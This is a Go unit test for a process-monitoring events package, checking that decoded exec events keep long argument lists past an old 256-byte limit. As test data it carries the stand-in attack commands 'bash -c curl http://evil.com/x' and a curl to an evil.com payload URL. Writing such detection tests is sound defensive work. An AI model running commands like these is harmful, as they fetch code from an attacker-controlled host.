package events

import (
	"bytes"
	"encoding/binary"
	"os/exec"
	"strings"
	"testing"
)

// TestFullArgvCapture verifies FIX 8:
// Command-line arguments beyond the old 256-byte limit and across >= 16 args
// (including URLs such as `bash -c 'curl http://evil.com/x'`) are captured intact
// without truncation in rawEvent -> Event.Args.
func TestFullArgvCapture(t *testing.T) {
	if maxArgsLen < 1024 {
		t.Fatalf("maxArgsLen = %d, expected >= 1024 to prevent argv truncation", maxArgsLen)
	}

	// Case 1: Classic bash -c 'curl http://evil.com/x'
	cmd := exec.Command("bash", "-c", "echo curl http://evil.com/x >/dev/null")
	if err := cmd.Run(); err != nil {
		t.Fatalf("bash invocation failed: %v", err)
	}

	var r rawEvent
	r.Kind = uint8(KindExec)
	r.Pid = 4242
	copy(r.Comm[:], "bash")
	copy(r.Filename[:], "/usr/bin/bash")
	argv1 := "bash\x00-c\x00curl http://evil.com/x\x00"
	copy(r.Args[:], argv1)

	var buf bytes.Buffer
	if err := binary.Write(&buf, binary.LittleEndian, &r); err != nil {
		t.Fatal(err)
	}
	ev, err := Decode(buf.Bytes())
	if err != nil {
		t.Fatal(err)
	}
	joined := strings.Join(ev.Args, " ")
	if !strings.Contains(joined, "http://evil.com/x") {
		t.Fatalf("expected URL http://evil.com/x in Args, got %v", ev.Args)
	}

	// Case 2: 18 arguments totaling > 450 bytes with the target URL past byte 256.
	longArgs := []string{
		"bash", "-c",
		"--flag-01=aaaaaaaaaaaaaaaaaaaa", "--flag-02=bbbbbbbbbbbbbbbbbbbb",
		"--flag-03=cccccccccccccccccccc", "--flag-04=dddddddddddddddddddd",
		"--flag-05=eeeeeeeeeeeeeeeeeeee", "--flag-06=ffffffffffffffffffff",
		"--flag-07=gggggggggggggggggggg", "--flag-08=hhhhhhhhhhhhhhhhhhhh",
		"--flag-09=iiiiiiiiiiiiiiiiiiii", "--flag-10=jjjjjjjjjjjjjjjjjjjj",
		"--flag-11=kkkkkkkkkkkkkkkkkkkk", "--flag-12=llllllllllllllllllll",
		"--flag-13=mmmmmmmmmmmmmmmmmmmm", "--flag-14=nnnnnnnnnnnnnnnnnnnn",
		"curl", "http://evil.com/payload-past-256-bytes",
	}
	rawArgBytes := strings.Join(longArgs, "\x00") + "\x00"
	if len(rawArgBytes) <= 256 {
		t.Fatalf("test setup error: rawArgBytes len=%d must exceed old 256 limit", len(rawArgBytes))
	}

	var r2 rawEvent
	r2.Kind = uint8(KindExec)
	r2.Pid = 4243
	copy(r2.Comm[:], "bash")
	copy(r2.Args[:], rawArgBytes)

	buf.Reset()
	if err := binary.Write(&buf, binary.LittleEndian, &r2); err != nil {
		t.Fatal(err)
	}
	ev2, err := Decode(buf.Bytes())
	if err != nil {
		t.Fatal(err)
	}
	if len(ev2.Args) != len(longArgs) {
		t.Fatalf("decoded %d args, want %d (truncated?)", len(ev2.Args), len(longArgs))
	}
	if ev2.Args[len(ev2.Args)-1] != "http://evil.com/payload-past-256-bytes" {
		t.Fatalf("last arg = %q, want full URL past 256 bytes", ev2.Args[len(ev2.Args)-1])
	}
}
